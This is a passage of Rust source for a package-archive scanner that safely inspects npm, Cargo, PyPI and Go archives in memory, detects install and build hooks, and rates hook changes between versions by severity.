use crate::error::LrdError;
use crate::model::{Ecosystem, RegistryFamily, Severity};
use base64::Engine;
use flate2::read::{DeflateDecoder, MultiGzDecoder};
use flate2::write::{DeflateEncoder, GzEncoder};
use flate2::Compression;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::cell::Cell;
use std::collections::{HashMap, HashSet};
use std::io::{Cursor, Read, Write};
use std::rc::Rc;

/// Hardened archive safety ceilings (in-memory only, zero disk extraction).
///
/// Only manifest and hook-relevant source entries are ever read into memory; every other entry
/// is streamed through (tar) or not decompressed at all (zip) while still counting against the
/// total expanded-stream budget. Hitting a budget makes the inspection *incomplete* (reported as
/// a Medium "uninspectable" finding by the rules layer); only path traversal and extreme
/// compression ratios are treated as unsafe archives.
pub const MAX_COMPRESSED_BYTES: usize = 32 * 1024 * 1024;
/// Total decompressed stream budget (outer `.take()` around the gzip decoder).
pub const MAX_TOTAL_EXPANDED_BYTES: usize = 256 * 1024 * 1024;
/// Total bytes of manifest entries retained in memory.
pub const MAX_RETAINED_BYTES: usize = 16 * 1024 * 1024;
/// Per-entry cap for retained manifest entries (`package.json`, `Cargo.toml`, `setup.py`, ...).
pub const MAX_ENTRY_BYTES: usize = 2 * 1024 * 1024;
/// Per-entry cap for scanned (not retained) source files (`*.rs`, `*.go`).
pub const MAX_SOURCE_ENTRY_BYTES: usize = 16 * 1024 * 1024;
pub const MAX_ARCHIVE_ENTRIES: usize = 65_536;
/// Hooks considered per archive (and per merged set of artifacts); beyond this the inspection
/// is incomplete.
pub const MAX_HOOKS_PER_ARCHIVE: usize = 4_096;
/// Expanded/compressed ratio at or above which an over-budget archive is treated as a bomb.
pub const BOMB_RATIO: u64 = 100;

#[derive(Debug, Clone, Copy, Eq, PartialEq)]
pub struct ArchiveLimits {
    pub max_compressed_bytes: usize,
    pub max_stream_bytes: usize,
    pub max_retained_bytes: usize,
    pub max_manifest_entry_bytes: usize,
    pub max_source_entry_bytes: usize,
    pub max_entries: usize,
    pub bomb_ratio: u64,
    pub max_hooks: usize,
}

impl Default for ArchiveLimits {
    fn default() -> Self {
        Self {
            max_compressed_bytes: MAX_COMPRESSED_BYTES,
            max_stream_bytes: MAX_TOTAL_EXPANDED_BYTES,
            max_retained_bytes: MAX_RETAINED_BYTES,
            max_manifest_entry_bytes: MAX_ENTRY_BYTES,
            max_source_entry_bytes: MAX_SOURCE_ENTRY_BYTES,
            max_entries: MAX_ARCHIVE_ENTRIES,
            bomb_ratio: BOMB_RATIO,
            max_hooks: MAX_HOOKS_PER_ARCHIVE,
        }
    }
}

#[derive(Debug, Clone, Copy, Eq, PartialEq, Ord, PartialOrd, Hash, Serialize, Deserialize)]
#[serde(rename_all = "snake_case")]
pub enum HookKind {
    NpmLifecycleScript,
    NpmNativeBinding,
    CargoBuildScript,
    CargoProcMacro,
    PythonSetupPy,
    PythonCustomBuildBackend,
    PythonWheelPthStartup,
    GoCgoImport,
    GoGenerateDirective,
    GoInitExec,
}

impl HookKind {
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::NpmLifecycleScript => "npm lifecycle script",
            Self::NpmNativeBinding => "npm native binding.gyp",
            Self::CargoBuildScript => "Cargo build.rs script",
            Self::CargoProcMacro => "Cargo proc-macro crate",
            Self::PythonSetupPy => "Python setup.py install hook",
            Self::PythonCustomBuildBackend => "Python custom PEP 517 build-backend",
            Self::PythonWheelPthStartup => "Python wheel .pth startup execution",
            Self::GoCgoImport => "Go cgo import \"C\"",
            Self::GoGenerateDirective => "Go //go:generate directive",
            Self::GoInitExec => "Go init() command/network execution",
        }
    }

    /// Whether a brand-new clean hook (with zero suspicious payload indicators)
    /// defaults to High severity (install-time scripts) vs Low (common benign Cargo build.rs).
    pub const fn high_when_newly_added_clean(self) -> bool {
        matches!(
            self,
            Self::NpmLifecycleScript
                | Self::NpmNativeBinding
                | Self::PythonSetupPy
                | Self::PythonCustomBuildBackend
                | Self::PythonWheelPthStartup
                | Self::GoCgoImport
                | Self::GoInitExec
        )
    }

    /// Severity and weight when an existing hook's *content* changed without introducing new
    /// payload indicators. Hooks whose text is itself the executed command (npm lifecycle
    /// commands, `.pth` import lines, the build-backend selection) stay High; install-time
    /// build definitions are Medium; compile-time sources that change on most releases
    /// (build.rs, proc-macro sources, cgo files) are Low unless they already carried
    /// indicators.
    pub const fn changed_content_severity(self, has_indicators: bool) -> (Severity, u8) {
        match self {
            Self::NpmLifecycleScript
            | Self::PythonWheelPthStartup
            | Self::PythonCustomBuildBackend => (Severity::High, 30),
            Self::NpmNativeBinding | Self::PythonSetupPy | Self::GoInitExec => {
                (Severity::Medium, 15)
            }
            Self::CargoBuildScript
            | Self::CargoProcMacro
            | Self::GoCgoImport
            | Self::GoGenerateDirective => {
                if has_indicators {
                    (Severity::Medium, 15)
                } else {
                    (Severity::Low, 5)
                }
            }
        }
    }
}

#[derive(Debug, Clone, Eq, PartialEq, Hash, Serialize, Deserialize)]
pub struct DetectedHook {
    pub kind: HookKind,
    /// Installed path of the hook, normalised so versioned archive prefixes (npm `package/`,
    /// crate `<name>-<version>/`, sdist `<name>-<version>/`, Go `<module>@<version>/`,
    /// wheel `<dist>-<version>.data/`) do not differ between versions.
    pub location: String,
    pub detail: String,
    pub payload_indicators: Vec<String>,
    /// SHA-256 (hex) of the hook's normalised content (script command, hook file, `.pth` line,
    /// or the combined proc-macro sources). Empty when the content could not be read.
    #[serde(default)]
    pub fingerprint: String,
}

#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct ArchiveInspection {
    /// Regular file entries seen.
    pub entry_count: usize,
    /// Decompressed bytes processed while inspecting.
    pub total_expanded_bytes: usize,
    pub hooks: Vec<DetectedHook>,
    /// Reasons the archive could not be fully inspected (budget exceeded, oversized manifest, ...).
    /// Empty means every hook-relevant entry was examined.
    #[serde(default)]
    pub incomplete: Vec<String>,
}

#[derive(Debug, Clone)]
pub struct HookDelta {
    pub hook: DetectedHook,
    /// The package was already locked before (version bump or in-place mutation).
    pub is_update_introduction: bool,
    /// For a hook that already existed at the same location: the previous content
    /// fingerprint (the hook's content changed). `None` for a newly introduced hook.
    pub previous_fingerprint: Option<String>,
    pub severity: Severity,
    pub weight: u8,
    /// Artifact the hook was found in, when several artifacts of the version were inspected.
    pub artifact: Option<String>,
}

/// Inspect raw bytes of a compressed package archive (`.tgz`, `.crate`, `.tar.gz`, `.whl`, `.zip`)
/// purely in memory with strict decompression-bomb, symlink, and path-traversal limits.
///
/// Errors: [`LrdError::ArchiveUnsafe`] for path traversal, decompression bombs and zip header/CRC tampering;
/// [`LrdError::Archive`] when the archive cannot be parsed or inspected at all. Budget overruns
/// that still allow a partial inspection are reported via [`ArchiveInspection::incomplete`].
pub fn inspect_archive(ecosystem: Ecosystem, bytes: &[u8]) -> Result<ArchiveInspection, LrdError> {
    inspect_archive_with_limits(ecosystem, bytes, &ArchiveLimits::default())
}

/// [`inspect_archive`] with explicit limits.
pub fn inspect_archive_with_limits(
    ecosystem: Ecosystem,
    bytes: &[u8],
    limits: &ArchiveLimits,
) -> Result<ArchiveInspection, LrdError> {
    if bytes.len() > limits.max_compressed_bytes {
        return Err(LrdError::Archive(format!(
            "compressed archive size {} exceeds {} byte inspection limit",
            bytes.len(),
            limits.max_compressed_bytes
        )));
    }

    let classify = |path: &str| classify_entry(ecosystem, path);
    let outcome = read_archive(bytes, limits, &classify)?;

    let mut hooks = Vec::new();
    let mut incomplete = outcome.incomplete.clone();
    match ecosystem.registry_family() {
        RegistryFamily::Npm => inspect_npm_files(&outcome.files, &mut hooks, &mut incomplete),
        RegistryFamily::Cargo => inspect_cargo_files(&outcome.files, &mut hooks, &mut incomplete),
        RegistryFamily::Pypi => {
            let root = detect_single_root_prefix(&outcome.all_paths);
            inspect_python_files(&outcome.files, root.as_deref(), &mut hooks, &mut incomplete);
        }
        RegistryFamily::Go => inspect_go_files(&outcome.files, &mut hooks, &mut incomplete),
    }
    if hooks.len() > limits.max_hooks {
        let dropped = hooks.len() - limits.max_hooks;
        hooks.truncate(limits.max_hooks);
        incomplete.push(hook_budget_reason(dropped, limits.max_hooks));
    }

    Ok(ArchiveInspection {
        entry_count: outcome.entry_count,
        total_expanded_bytes: usize::try_from(outcome.stream_bytes).unwrap_or(usize::MAX),
        hooks,
        incomplete,
    })
}

/// Compare base vs head archive inspections by hook *content*, so unchanged benign hooks (such
/// as `esbuild`'s unchanged `postinstall` or `libc`'s unchanged `build.rs`) stay silent on
/// routine version bumps while any change to an existing hook's content is reported.
///
/// Hooks are matched by kind and normalised installed location. A head hook is:
/// - unchanged (skipped) when a base hook in the same slot has the same content fingerprint
///   and detail and no new payload indicator appeared;
/// - *changed* when the slot existed but the content differs: Critical with new indicators,
///   otherwise [`HookKind::changed_content_severity`];
/// - *new* when the slot did not exist: Critical with indicators, otherwise High on an update
///   (or by kind on a newly added package).
pub fn diff_archive_hooks(
    base: Option<&ArchiveInspection>,
    head: &ArchiveInspection,
) -> Vec<HookDelta> {
    let mut deltas = Vec::new();
    let is_bump = base.is_some();

    // Index the base once by (kind, location): each head hook then costs one map lookup plus
    // set lookups for its own indicators, so the whole comparison is linear in hook count.
    let mut slots: HashMap<(HookKind, &str), BaseSlot<'_>> = HashMap::new();
    if let Some(b) = base {
        for bh in b.hooks.iter().take(MAX_HOOKS_PER_ARCHIVE) {
            count_hook_ops(1);
            let slot = slots
                .entry((bh.kind, bh.location.as_str()))
                .or_insert_with(|| BaseSlot {
                    first_fingerprint: bh.fingerprint.as_str(),
                    contents: HashSet::new(),
                    indicators: HashSet::new(),
                });
            slot.contents
                .insert((bh.fingerprint.as_str(), bh.detail.as_str()));
            slot.indicators
                .extend(bh.payload_indicators.iter().map(String::as_str));
        }
    }

    for h in head.hooks.iter().take(MAX_HOOKS_PER_ARCHIVE) {
        let has_payload = !h.payload_indicators.is_empty();
        count_hook_ops(1);
        let slot = slots.get(&(h.kind, h.location.as_str()));

        let (severity, weight, previous_fingerprint) = if !is_bump {
            if has_payload {
                (Severity::Critical, 45, None)
            } else if h.kind.high_when_newly_added_clean() {
                (Severity::High, 30, None)
            } else {
                (Severity::Low, 5, None)
            }
        } else if let Some(slot) = slot {
            count_hook_ops(h.payload_indicators.len().max(1));
            let new_indicator = h
                .payload_indicators
                .iter()
                .any(|i| !slot.indicators.contains(i.as_str()));
            let unchanged = slot
                .contents
                .contains(&(h.fingerprint.as_str(), h.detail.as_str()));
            if unchanged && !new_indicator {
                continue;
            }
            let previous = slot.first_fingerprint.to_string();
            if new_indicator {
                (Severity::Critical, 45, Some(previous))
            } else {
                let (sev, w) = h.kind.changed_content_severity(has_payload);
                (sev, w, Some(previous))
            }
        } else if has_payload {
            (Severity::Critical, 45, None)
        } else {
            (Severity::High, 30, None)
        };

        deltas.push(HookDelta {
            hook: h.clone(),
            is_update_introduction: is_bump,
            previous_fingerprint,
            severity,
            weight,
            artifact: None,
        });
    }

    deltas
}

/// Splits a wheel file name (`{dist}-{version}(-{build})?-{python}-{abi}-{platform}.whl`)
/// into `(dist, build, python, abi, platform)`, with the distribution name normalised.
/// Anything between the version and the tags (normally just the build tag) is kept as the
/// build part, so distinct files never share a key.
fn wheel_parts(file: &str) -> Option<(String, Option<String>, &str, &str, &str)> {
    let stem = file.strip_suffix(".whl").unwrap_or(file);
    let parts: Vec<&str> = stem.split('-').collect();
    let n = parts.len();
    if n < 5 {
        return None;
    }
    let dist = parts[0].to_ascii_lowercase().replace('.', "_");
    let build = (n >= 6).then(|| parts[2..n - 3].join("-"));
    Some((dist, build, parts[n - 3], parts[n - 2], parts[n - 1]))
}

/// Sdist extensions recognised when stripping the version from a file name.
const SDIST_EXTENSIONS: [&str; 6] = [".tar.gz", ".tar.bz2", ".tar.xz", ".tgz", ".zip", ".tar"];

/// The artifact file name without its version (see [`artifact_match_key`]).
fn exact_match_key(label: &str) -> String {
    if let Some(file) = label.strip_prefix("wheel:") {
        if let Some((dist, build, py, abi, plat)) = wheel_parts(file) {
            return match build {
                Some(b) => format!("wheel:{dist}-{b}-{py}-{abi}-{plat}"),
                None => format!("wheel:{dist}-{py}-{abi}-{plat}"),
            };
        }
        return label.to_string();
    }
    if let Some(file) = label.strip_prefix("sdist:") {
        let lower = file.to_ascii_lowercase();
        let ext = SDIST_EXTENSIONS
            .iter()
            .find(|e| lower.ends_with(*e))
            .copied()
            .unwrap_or("");
        let stem = &lower[..lower.len() - ext.len()];
        let name = stem.rsplit_once('-').map_or(stem, |(n, _)| n);
        let name = name.replace(['.', '-'], "_");
        return format!("sdist:{name}{ext}");
    }
    label.to_string()
}

/// Key pairing corresponding artifacts of two versions of a package: the artifact file name
/// without its version. Wheels keep their normalised name, build tag and full
/// `python-abi-platform` tag set (`wheel:demo-1-cp312-cp312-manylinux_2_17_x86_64`), sdists
/// their name and extension (`sdist:demo.tar.gz`); anything else (single-artifact
/// ecosystems) is keyed by its label.
pub fn artifact_match_key(label: &str) -> String {
    exact_match_key(label)
}

/// Base artifacts indexed by exact match key ([`artifact_match_key`]); each key keeps one
/// artifact (the greatest label, for determinism), never a merge of several.
#[derive(Default)]
struct CounterpartIndex<'a> {
    exact: HashMap<String, (&'a str, &'a ArchiveInspection)>,
}

impl<'a> CounterpartIndex<'a> {
    fn new(base: &'a [(String, ArchiveInspection)]) -> Self {
        let mut idx = Self::default();
        for (label, insp) in base {
            count_hook_ops(1);
            let slot = idx
                .exact
                .entry(exact_match_key(label))
                .or_insert((label, insp));
            if label.as_str() > slot.0 {
                *slot = (label, insp);
            }
        }
        idx
    }

    /// The base artifact corresponding to `label`: the same file minus its version (same
    /// normalised name, build tag and full tag triple; for sdists the same extension).
    /// There is no fallback to other build tags, Python tags or platforms: `None` when the
    /// base has no such file.
    fn counterpart(&self, label: &str) -> Option<&'a ArchiveInspection> {
        count_hook_ops(1);
        self.exact.get(&exact_match_key(label)).map(|(_, i)| *i)
    }
}

/// Hook deltas for a package version inspected as several artifacts (e.g. one wheel per
/// platform). Each head artifact is compared with its own counterpart in the base (see
/// [`CounterpartIndex::counterpart`]), so a hook changed in one wheel is not hidden by
/// identical content in another base wheel; base artifacts are never merged. A head artifact
/// without an exact counterpart (a new platform, build tag or Python tag, another sdist
/// extension, or a switch from wheels to an sdist) is compared
/// with an empty base: all its hooks are new for that artifact. Identical deltas found in
/// several artifacts are reported once.
pub fn diff_artifact_hooks(
    base: Option<&[(String, ArchiveInspection)]>,
    head: &[(String, ArchiveInspection)],
) -> Vec<HookDelta> {
    let labelled = head.len() > 1;
    let index = base.map(CounterpartIndex::new);
    let empty = ArchiveInspection::default();
    let mut seen: HashSet<(HookKind, String, String, Option<String>)> = HashSet::new();
    let mut out = Vec::new();
    for (label, insp) in head {
        let deltas = match &index {
            None => diff_archive_hooks(None, insp),
            Some(idx) => diff_archive_hooks(Some(idx.counterpart(label).unwrap_or(&empty)), insp),
        };
        for mut d in deltas {
            count_hook_ops(1);
            let id = (
                d.hook.kind,
                d.hook.location.clone(),
                d.hook.fingerprint.clone(),
                d.previous_fingerprint.clone(),
            );
            if seen.insert(id) {
                if labelled {
                    d.artifact = Some(label.clone());
                }
                out.push(d);
            }
        }
    }
    out
}

/// Base hooks sharing one `(kind, location)` slot.
struct BaseSlot<'a> {
    first_fingerprint: &'a str,
    contents: HashSet<(&'a str, &'a str)>,
    indicators: HashSet<&'a str>,
}

/// Combine the inspections of several artifacts of one package version (e.g. the locked sdist
/// and wheels of a PyPI release) into one: hooks are united (identical hooks once, at most
/// [`MAX_HOOKS_PER_ARCHIVE`] in total, beyond which the result is incomplete), counts are
/// summed, and incomplete reasons are labelled with their artifact when there are several.
pub fn merge_inspections(parts: Vec<(String, ArchiveInspection)>) -> ArchiveInspection {
    let labelled = parts.len() > 1;
    let mut out = ArchiveInspection::default();
    let mut seen: HashSet<DetectedHook> = HashSet::new();
    let mut dropped = 0usize;
    for (label, part) in parts {
        out.entry_count = out.entry_count.saturating_add(part.entry_count);
        out.total_expanded_bytes = out
            .total_expanded_bytes
            .saturating_add(part.total_expanded_bytes);
        for h in part.hooks {
            count_hook_ops(1);
            if seen.contains(&h) {
                continue;
            }
            if out.hooks.len() >= MAX_HOOKS_PER_ARCHIVE {
                dropped += 1;
                continue;
            }
            seen.insert(h.clone());
            out.hooks.push(h);
        }
        for r in part.incomplete {
            out.incomplete
                .push(if labelled { format!("{label}: {r}") } else { r });
        }
    }
    if dropped > 0 {
        out.incomplete
            .push(hook_budget_reason(dropped, MAX_HOOKS_PER_ARCHIVE));
    }
    out
}

fn hook_budget_reason(dropped: usize, budget: usize) -> String {
    format!("{dropped} hooks beyond the {budget} hook budget were not compared")
}

#[cfg(test)]
thread_local! {
    /// Test-only count of hook comparisons/lookups performed by the delta and merge code.
    static HOOK_OPS: Cell<u64> = const { Cell::new(0) };
}

/// Record `n` hook comparisons (test builds only).
#[inline]
fn count_hook_ops(n: usize) {
    #[cfg(test)]
    HOOK_OPS.with(|c| c.set(c.get().saturating_add(n as u64)));
    #[cfg(not(test))]
    let _ = n;
}

/// SHA-256 (hex) of content with CRLF line endings normalised to LF.
fn content_fingerprint(data: &[u8]) -> String {
    let mut hasher = Sha256::new();
    let mut i = 0;
    while i < data.len() {
        if data[i] == b'\r' && data.get(i + 1) == Some(&b'\n') {
            i += 1;
            continue;
        }
        hasher.update([data[i]]);
        i += 1;
    }
    hex::encode(hasher.finalize())
}

/// Compute authentic Go `dirhash.Hash1` (`h1:<base64(SHA256(sorted "<hex_sha256(file)>  <path>\n"))>`)
/// over a Go module `.zip` archive in memory.
pub fn compute_go_dirhash_h1(zip_bytes: &[u8]) -> Result<String, LrdError> {
    if !is_zip_magic(zip_bytes) {
        return Err(LrdError::Archive(
            "expected zip archive for Go dirhash.Hash1".to_string(),
        ));
    }
    let limits = ArchiveLimits::default();
    let outcome = read_archive(zip_bytes, &limits, &|_| EntryClass::Digest)?;
    if let Some(reason) = outcome.incomplete.first() {
        return Err(LrdError::Archive(format!(
            "cannot compute Go dirhash over incompletely read archive: {reason}"
        )));
    }
    let mut files: Vec<(String, String)> = Vec::with_capacity(outcome.files.len());
    for f in outcome.files {
        match f.content {
            EntryContent::Digest(hex) => files.push((f.path, hex)),
            _ => {
                return Err(LrdError::Archive(format!(
                    "cannot compute Go dirhash: entry '{}' was not hashed",
                    f.path
                )))
            }
        }
    }
    files.sort_by(|a, b| a.0.cmp(&b.0));

    let mut summary = String::new();
    for (path, file_hash) in files {
        summary.push_str(&file_hash);
        summary.push_str("  ");
        summary.push_str(&path);
        summary.push('\n');
    }

    let final_hash = Sha256::digest(summary.as_bytes());
    let encoded = base64::engine::general_purpose::STANDARD.encode(final_hash);
    Ok(format!("h1:{encoded}"))
}

/// Build an in-memory gzipped tar archive (`.tgz`, `.crate`, `.tar.gz`) for tests and replay fixtures.
pub fn build_tar_gz_in_memory(files: &[(&str, &[u8])]) -> Result<Vec<u8>, LrdError> {
    let encoder = GzEncoder::new(Vec::new(), Compression::fast());
    let mut builder = tar::Builder::new(encoder);
    for &(path, data) in files {
        let mut header = tar::Header::new_gnu();
        header.set_size(data.len() as u64);
        header.set_mode(0o644);
        header.set_cksum();
        builder
            .append_data(&mut header, path, data)
            .map_err(|e| LrdError::Archive(format!("failed to build tar entry '{path}': {e}")))?;
    }
    let encoder = builder
        .into_inner()
        .map_err(|e| LrdError::Archive(format!("failed to finalize tar: {e}")))?;
    encoder
        .finish()
        .map_err(|e| LrdError::Archive(format!("failed to finish gzip: {e}")))
}

/// Build an in-memory valid Deflate ZIP archive (`.whl`, `.zip`) without external zip dependencies.
pub fn build_zip_in_memory(files: &[(&str, &[u8])]) -> Result<Vec<u8>, LrdError> {
    let mut buf: Vec<u8> = Vec::new();
    let mut cd: Vec<u8> = Vec::new();

    for &(name, data) in files {
        let name_bytes = name.as_bytes();
        let local_offset = buf.len() as u32;
        let crc = crc32_ieee(data);

        let mut enc = DeflateEncoder::new(Vec::new(), Compression::fast());
        enc.write_all(data)
            .map_err(|e| LrdError::Archive(format!("deflate write failed: {e}")))?;
        let compressed = enc
            .finish()
            .map_err(|e| LrdError::Archive(format!("deflate finish failed: {e}")))?;

        let comp_len = compressed.len() as u32;
        let uncomp_len = data.len() as u32;
        let name_len = name_bytes.len() as u16;

        // Local File Header (0x04034b50)
        buf.extend_from_slice(&0x0403_4b50u32.to_le_bytes());
        buf.extend_from_slice(&20u16.to_le_bytes()); // version needed
        buf.extend_from_slice(&0u16.to_le_bytes()); // flags
        buf.extend_from_slice(&8u16.to_le_bytes()); // method: Deflate
        buf.extend_from_slice(&0u16.to_le_bytes()); // mod time
        buf.extend_from_slice(&0u16.to_le_bytes()); // mod date
        buf.extend_from_slice(&crc.to_le_bytes());
        buf.extend_from_slice(&comp_len.to_le_bytes());
        buf.extend_from_slice(&uncomp_len.to_le_bytes());
        buf.extend_from_slice(&name_len.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes()); // extra len
        buf.extend_from_slice(name_bytes);
        buf.extend_from_slice(&compressed);

        // Central Directory Header (0x02014b50)
        cd.extend_from_slice(&0x0201_4b50u32.to_le_bytes());
        cd.extend_from_slice(&((3u16 << 8) | 20u16).to_le_bytes()); // made by Unix
        cd.extend_from_slice(&20u16.to_le_bytes()); // version needed
        cd.extend_from_slice(&0u16.to_le_bytes()); // flags
        cd.extend_from_slice(&8u16.to_le_bytes()); // method: Deflate
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&crc.to_le_bytes());
        cd.extend_from_slice(&comp_len.to_le_bytes());
        cd.extend_from_slice(&uncomp_len.to_le_bytes());
        cd.extend_from_slice(&name_len.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes()); // extra
        cd.extend_from_slice(&0u16.to_le_bytes()); // comment
        cd.extend_from_slice(&0u16.to_le_bytes()); // disk start
        cd.extend_from_slice(&0u16.to_le_bytes()); // int attrs
        cd.extend_from_slice(&((0o100644u32) << 16).to_le_bytes()); // Unix regular file
        cd.extend_from_slice(&local_offset.to_le_bytes());
        cd.extend_from_slice(name_bytes);
    }

    let cd_offset = buf.len() as u32;
    let cd_size = cd.len() as u32;
    let count = files.len() as u16;
    buf.extend_from_slice(&cd);

    // End of Central Directory (0x06054b50)
    buf.extend_from_slice(&0x0605_4b50u32.to_le_bytes());
    buf.extend_from_slice(&0u16.to_le_bytes());
    buf.extend_from_slice(&0u16.to_le_bytes());
    buf.extend_from_slice(&count.to_le_bytes());
    buf.extend_from_slice(&count.to_le_bytes());
    buf.extend_from_slice(&cd_size.to_le_bytes());
    buf.extend_from_slice(&cd_offset.to_le_bytes());
    buf.extend_from_slice(&0u16.to_le_bytes());

    Ok(buf)
}

fn is_gzip_magic(bytes: &[u8]) -> bool {
    bytes.len() >= 2 && bytes[0] == 0x1f && bytes[1] == 0x8b
}

fn is_zip_magic(bytes: &[u8]) -> bool {
    bytes.len() >= 4 && bytes[0] == b'P' && bytes[1] == b'K' && (bytes[2] == 3 || bytes[2] == 5)
}

// ---------------------------------------------------------------------------
// Bounded archive reader
// ---------------------------------------------------------------------------

/// How a regular-file entry is handled while streaming an archive.
#[derive(Debug, Clone, Copy, Eq, PartialEq)]
enum EntryClass {
    /// Not hook-relevant: skipped (tar: streamed through; zip: never decompressed).
    Skip,
    /// Small manifest retained in memory (bounded per entry and in total).
    Manifest,
    /// Source file scanned for hook facts; bytes are dropped after scanning.
    Source,
    /// SHA-256 of the full content (streaming, nothing retained). Used for Go dirhash.
    Digest,
}

/// Hook-relevant facts extracted from a scanned source file.
#[derive(Debug, Clone, Default)]
struct SourceFacts {
    /// Content fingerprint (see [`content_fingerprint`]).
    digest: String,
    indicators: Vec<String>,
    cgo_import: bool,
    go_generate: bool,
    init_exec: bool,
}

impl SourceFacts {
    fn scan(data: &[u8]) -> Self {
        let text = String::from_utf8_lossy(data);
        let text = text.replace("\r\n", "\n");
        Self {
            digest: content_fingerprint(data),
            indicators: scan_payload_indicators(&text),
            cgo_import: has_go_cgo_import(&text),
            go_generate: text
                .lines()
                .any(|l| l.trim_start().starts_with("//go:generate ")),
            init_exec: text.contains("func init()")
                && (text.contains("\"os/exec\"")
                    || text.contains("exec.Command")
                    || text.contains("syscall.Exec")),
        }
    }
}

#[derive(Debug, Clone)]
enum EntryContent {
    Manifest(Vec<u8>),
    Source(SourceFacts),
    Digest(String),
    /// Hook-relevant entry that exceeded its size budget and was not examined.
    Oversized(u64),
}

#[derive(Debug, Clone)]
struct ArchiveFile {
    path: String,
    content: EntryContent,
}

#[derive(Debug, Default)]
struct ReadOutcome {
    files: Vec<ArchiveFile>,
    /// Every regular-file path (used for single-root detection).
    all_paths: Vec<String>,
    entry_count: usize,
    stream_bytes: u64,
    incomplete: Vec<String>,
}

fn read_archive(
    bytes: &[u8],
    limits: &ArchiveLimits,
    classify: &dyn Fn(&str) -> EntryClass,
) -> Result<ReadOutcome, LrdError> {
    if is_zip_magic(bytes) {
        read_zip_bounded(bytes, limits, classify)
    } else if is_gzip_magic(bytes) {
        read_tar_gz_bounded(bytes, limits, classify)
    } else {
        Err(LrdError::Archive(
            "unsupported archive format (expected gzip tar or zip)".to_string(),
        ))
    }
}

/// Error for an archive whose expanded size exceeds `limit` with an extreme ratio, else `None`.
fn bomb_error(expanded: u64, compressed: usize, limits: &ArchiveLimits) -> Option<LrdError> {
    let compressed = (compressed as u64).max(1);
    if expanded > limits.max_stream_bytes as u64 && expanded / compressed >= limits.bomb_ratio {
        Some(LrdError::ArchiveUnsafe(format!(
            "decompression bomb: more than {} expanded bytes from {compressed} compressed bytes (ratio >= {}:1)",
            limits.max_stream_bytes,
            expanded / compressed
        )))
    } else {
        None
    }
}

/// Counts bytes pulled through the outer `.take()` so the budget can be checked while the
/// tar reader owns the stream.
struct CountingReader<R> {
    inner: R,
    count: Rc<Cell<u64>>,
}

impl<R: Read> Read for CountingReader<R> {
    fn read(&mut self, buf: &mut [u8]) -> std::io::Result<usize> {
        let n = self.inner.read(buf)?;
        self.count.set(self.count.get().saturating_add(n as u64));
        Ok(n)
    }
}

/// Bounded tar.gz reader. Concatenated gzip members are decoded (`MultiGzDecoder`, matching
/// Python `tarfile` and Node zlib), behind an OUTER `.take(max_stream_bytes + 1)` placed before
/// `tar::Archive::new(...)`, so skipped entries and trailing padding cannot bypass the budget.
fn read_tar_gz_bounded(
    bytes: &[u8],
    limits: &ArchiveLimits,
    classify: &dyn Fn(&str) -> EntryClass,
) -> Result<ReadOutcome, LrdError> {
    let budget = limits.max_stream_bytes as u64;
    let count = Rc::new(Cell::new(0u64));
    let limited = MultiGzDecoder::new(Cursor::new(bytes)).take(budget + 1);
    let mut archive = tar::Archive::new(CountingReader {
        inner: limited,
        count: Rc::clone(&count),
    });

    let mut out = ReadOutcome::default();
    let mut retained = 0usize;
    let over_budget = |c: &Rc<Cell<u64>>| c.get() > budget;

    let entries = archive
        .entries()
        .map_err(|e| LrdError::Archive(format!("invalid tar stream: {e}")))?;

    let mut stopped_early = false;
    for entry_res in entries {
        let mut entry = match entry_res {
            Ok(e) => e,
            Err(_) if over_budget(&count) => {
                stopped_early = true;
                break;
            }
            Err(e) => {
                return Err(LrdError::Archive(format!("corrupt tar entry: {e}")));
            }
        };
        let raw_path = entry
            .path()
            .map_err(|e| LrdError::Archive(format!("invalid tar path: {e}")))?
            .to_string_lossy()
            .into_owned();
        let clean_path = validate_archive_path(&raw_path)?;

        // Ignore directories, symlinks, hardlinks, FIFOs, and device nodes.
        if !entry.header().entry_type().is_file() {
            continue;
        }
        out.entry_count += 1;
        if out.entry_count > limits.max_entries {
            out.incomplete.push(format!(
                "archive has more than {} entries; remaining entries were not inspected",
                limits.max_entries
            ));
            stopped_early = true;
            break;
        }
        out.all_paths.push(clean_path.clone());

        let class = classify(&clean_path);
        if class == EntryClass::Skip {
            continue;
        }
        let declared = entry.header().size().unwrap_or(u64::MAX);
        let cap = match class {
            EntryClass::Manifest => limits
                .max_manifest_entry_bytes
                .min(limits.max_retained_bytes.saturating_sub(retained)),
            EntryClass::Source => limits.max_source_entry_bytes,
            EntryClass::Digest | EntryClass::Skip => usize::MAX,
        } as u64;

        let content = if class == EntryClass::Digest {
            let mut hasher = Sha256::new();
            if let Err(e) = std::io::copy(&mut entry, &mut hasher) {
                if over_budget(&count) {
                    stopped_early = true;
                    break;
                }
                return Err(LrdError::Archive(format!(
                    "failed reading tar entry '{clean_path}': {e}"
                )));
            }
            EntryContent::Digest(hex::encode(hasher.finalize()))
        } else if declared > cap {
            EntryContent::Oversized(declared)
        } else {
            let mut data = Vec::new();
            if let Err(e) = entry.by_ref().take(cap + 1).read_to_end(&mut data) {
                if over_budget(&count) {
                    stopped_early = true;
                    break;
                }
                return Err(LrdError::Archive(format!(
                    "failed reading tar entry '{clean_path}': {e}"
                )));
            }
            if over_budget(&count) {
                stopped_early = true;
                break;
            }
            if data.len() as u64 > cap {
                EntryContent::Oversized(data.len() as u64)
            } else if class == EntryClass::Manifest {
                retained += data.len();
                EntryContent::Manifest(data)
            } else {
                EntryContent::Source(SourceFacts::scan(&data))
            }
        };
        out.files.push(ArchiveFile {
            path: clean_path,
            content,
        });
    }

    // Drain whatever follows the tar end-of-archive marker (padding, extra members) so the
    // budget also covers bytes the tar reader never looked at.
    let mut outer = archive.into_inner();
    if !stopped_early {
        let mut drain_buf = [0u8; 8192];
        loop {
            match outer.read(&mut drain_buf) {
                Ok(0) => break,
                Ok(_) => {
                    if over_budget(&count) {
                        break;
                    }
                }
                Err(e) => {
                    if over_budget(&count) {
                        break;
                    }
                    return Err(LrdError::Archive(format!("corrupt gzip stream: {e}")));
                }
            }
        }
    }

    out.stream_bytes = count.get().min(budget);
    if over_budget(&count) {
